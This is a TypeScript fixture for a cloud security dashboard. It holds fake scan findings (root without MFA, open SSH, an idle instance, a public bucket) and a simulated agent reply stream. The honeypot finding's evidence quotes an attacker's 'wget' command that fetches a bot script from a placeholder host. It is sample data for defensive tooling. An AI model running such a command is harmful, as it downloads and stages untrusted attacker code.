import type { FindingsResponse } from "@/lib/api"
import type { AgentEvent } from "@/lib/stream"

// Same shape as the real GET response of the findings Lambda (checked in fixtures.test.ts).
export const FAKE_FINDINGS: FindingsResponse = {
  score: 37,
  findings: [
    {
      finding_id: "root_no_mfa#account",
      source: "scan",
      type: "root_no_mfa",
      resource: "root",
      resource_name: null,
      severity: "critical",
      monthly_cost: null,
      evidence: {},
      explanation: {
        summary: "The root user has no MFA.",
        risk: "A leaked password gives full control of the account.",
        fix_steps: "Enable MFA for root in the IAM console.",
      },
      action: "manual",
      status: "open",
      created_at: "2026-12-19T19:40:00Z",
    },
    {
      finding_id: "sg_open_ssh#sg-0abc123",
      source: "scan",
      type: "sg_open_ssh",
      resource: "sg-0abc123",
      resource_name: "prod-web-sg",
      severity: "high",
      monthly_cost: null,
      evidence: { port: 22, cidr: "0.0.0.0/0" },
      explanation: {
        summary: "SSH (port 22) is open to the whole internet on prod-web-sg.",
        risk: "Anyone can try to guess your server password.",
        fix_steps: "Remove the 0.0.0.0/0 rule for port 22.",
      },
      action: "fix",
      status: "open",
      created_at: "2026-12-19T19:40:00Z",
    },
    {
      finding_id: "honeypot_attacker#203.0.113.45",
      source: "honeypot",
      type: "honeypot_attacker",
      resource: "203.0.113.45",
      resource_name: null,
      severity: "high",
      monthly_cost: null,
      evidence: { event_count: 412, score: 9, commands: ["uname -a", "wget http://198.51.100.7/bot.sh"] },
      explanation: {
        summary: "This IP logged in to the honeypot and downloaded a script.",
        risk: "It is an active attacker scanning the internet.",
        fix_steps: "Block the IP in the network ACL.",
      },
      action: "block",
      status: "open",
      created_at: "2026-12-19T19:52:00Z",
    },
    {
      finding_id: "ec2_idle#i-0def456",
      source: "scan",
      type: "ec2_idle",
      resource: "i-0def456",
      resource_name: "old-test-server",
      severity: "cost",
      monthly_cost: 30.37,
      evidence: { avg_cpu: 1.2 },
      explanation: {
        summary: "This instance used under 5% CPU in the last 24 hours.",
        risk: "You pay for a server that does nothing.",
        fix_steps: "Stop the instance if nobody uses it.",
      },
      action: "fix",
      status: "pending",
      created_at: "2026-12-19T19:40:00Z",
    },
    {
      finding_id: "s3_public#old-backups",
      source: "scan",
      type: "s3_public",
      resource: "old-backups",
      resource_name: null,
      severity: "high",
      monthly_cost: null,
      evidence: {},
      explanation: null,
      action: "fix",
      status: "fixed",
      created_at: "2026-12-18T10:00:00Z",
    },
  ],
  pending_actions: [
    {
      action_id: "act-7f3c2a",
      finding_id: "ec2_idle#i-0def456",
      proposed_by: "agent",
      reason: "Nobody used this server in 24 hours and it costs $30 a month.",
      status: "pending",
      created_at: "2026-12-19T20:05:00Z",
    },
  ],
  stats: {
    by_severity: { critical: 1, high: 2, medium: 0, low: 0, cost: 1 },
    by_status: { open: 3, pending: 1, fixed: 1, blocked: 0 },
    monthly_cost_open: 30.37,
    pending_actions: 1,
    ai_calls: { today: 7, limit: 50 },
    honeypot: { events: 12480, incidents: 37, suspicious: 9, ai_calls: 3 },
  },
}

const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms))

export async function* fakeAgentStream(message: string): AsyncGenerator<AgentEvent> {
  yield { type: "reasoning", text: `The user asked: "${message.slice(0, 80)}". ` }
  await sleep(400)
  yield { type: "reasoning", text: "I should check the open findings first." }
  await sleep(400)
  yield { type: "tool_start", id: "t1", name: "list_findings", input: { status: "open" } }
  await sleep(900)
  yield { type: "tool_end", id: "t1", output: { count: 4, top: ["root_no_mfa", "sg_open_ssh"] } }
  const answer =
    "Fake reply (no agent URL set). Fix these first:\n\n1. Turn on MFA for root.\n2. Close SSH to the internet on prod-web-sg: the honeypot saw 400 SSH attacks today."
  for (const word of answer.split(/(?<= )/)) {
    await sleep(30)
    yield { type: "text", text: word }
  }
}
